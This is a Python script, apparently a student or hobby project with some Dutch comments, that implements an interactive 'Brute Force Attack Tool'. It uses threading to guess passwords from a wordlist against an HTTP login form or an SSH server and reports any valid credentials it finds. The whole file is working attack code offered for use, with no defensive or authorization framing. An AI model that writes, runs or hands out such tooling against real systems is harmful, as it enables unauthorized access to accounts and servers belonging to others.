# This code includes both HTTP and SSH
import requests
import paramiko
from threading import Thread, Event
from pathlib import Path
from time import sleep

def load_wordlist(file_path):
    # Check if file exists
    path = Path(file_path)
    if not path.exists():
        print(f"File {path} does not exist.")
        return

    
    with open(file_path, 'r') as file:
        return [line.strip() for line in file.readlines()]
    
def attempt_login(username, password, url):
    try:
        session = requests.Session()
        login_credentials = {
            'username': username,
            'password': password
        }
        
        # timeout and better headers
        headers = {
            'User-Agent': 'BruteForceTester/1.0',
            'Accept': 'text/html'
        }
        
        response = session.post(url, data=login_credentials, headers=headers, timeout=5)
        
        # robust success detection
        if response.status_code == 200:
            response_text = response.text.lower()
            success_phrases = ["login successful", "success", "welcome", "logged in"]
            if any(phrase in response_text for phrase in success_phrases):
                return True
            return False
        
    except Exception as e:
        print(f"Login attempt failed: {str(e)}")
        return False

def http_brute_force(username, password_list, url, max_threads=6):
    active_threads = [] # lijst van actieve threads
    found = Event() # Event om aan te geven dat een geldige login is gevonden
    delay_between_requests = 0.5  # delay tussen elke login poging
    
    def attempt_wrapper(password, result_container):
        if not found.is_set():
            print(f"Trying: {username}:{password}")
            try:
                if attempt_login(username, password, url):
                    result_container[0] = (username, password)
                    found.set()
                    print(f"\nValid credentials found: {username}:{password}")
            except Exception as e:
                print(f"Error trying {username}:{password} - {str(e)}")
    
    # list gemaakt om de resultaten op te slaan
    result_container = [None]
    
    # threads aanmaken en starten
    for password in password_list:
        if found.is_set():
            break
            
        while len(active_threads) >= max_threads:
            active_threads = [t for t in active_threads if t.is_alive()]
            sleep(0.1)
            """
                - for t in active_threads: Loop door alle threads in de lijst
                - if t.is_alive(): Controleer of elke thread nog draait
                    - is_alive() is een Thread-methode die True teruggeeft als de thread nog actief is
                - [ ... ]: Maakt een nieuwe lijst met alleen de threads die de conditie voldoen
            """
            
        t = Thread(target=attempt_wrapper, args=(password, result_container))
        t.start()
        active_threads.append(t)
        sleep(delay_between_requests)
        
    for t in active_threads:
        t.join()
        
    if not found.is_set():
        print("\nNo valid credentials found")
    return result_container[0]

def ssh_brute_force(username, password_list, target_ip, port=22, max_threads=6):
    active_threads = [] 
    found = Event() 
    delay_between_requests = 0.5
    
    def ssh_attempt(password):
        if not found.is_set():
            print(f"Trying ssh credentials: {username} : {password}")
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            try:
                ssh.connect(target_ip, port=22, username=username, password=password, timeout=3)
                print(f"Found valid SSH credentials: \nUsername: {username}\nPassword: {password}")
                found.set()
                ssh.close()
            except paramiko.AuthenticationException:
                pass
            except Exception as e:
                print(f"SSH connection error: {e}")
            finally:
                ssh.close()
                
    for password in password_list:
        if found.is_set():
            break
        
        while len(active_threads) >= max_threads:
            active_threads = [t for t in active_threads if t.is_alive()]
            sleep(0.1)
        
        thread = Thread(target=ssh_attempt, args=(password,))
        thread.start()
        active_threads.append(thread)
        sleep(delay_between_requests)
        
    for thread in active_threads:
        thread.join()
    if not found.is_set():
        print("No valid SSH credentials found.")
    
def brute_force(username, password_list, url, target_ip, method):
    if method == 'http':
        if url is None:
            raise ValueError("URL must be provided for HTTP brute force.")
        return http_brute_force(username, password_list, url)
    elif method == 'ssh':
        if target_ip is None:
            raise ValueError("Target IP must be provided for SSH brute force.")
        return ssh_brute_force(username, password_list, target_ip)
    else:
        print("Unsupported method. Use 'http' or 'ssh'.")
        return None

def main():
    print("\n=== Brute Force Attack Tool ===\n")
    username = input("Enter username you wish to brute force: ")
    wordlist_path = input("Enter the path to the wordlist file: ")
    method = input("Enter the attack method (http/ssh): ").lower()
    
    password_list = load_wordlist(wordlist_path)
    if not password_list:
        print("No passwords found in the wordlist.")
        return
    
    if method == 'http':
        url = input("Enter the target URL (e.g., http://example.com/login): ")
        brute_force(username, password_list, url, target_ip=None, method=method)
    elif method == 'ssh':
        target_ip = input("Enter the target IP address: ")
        brute_force(username, password_list, url=None, target_ip=target_ip, method=method)
    else:
        print("Invalid method. Please choose 'http' or 'ssh'.")
        return
    
if __name__ == "__main__":
    main()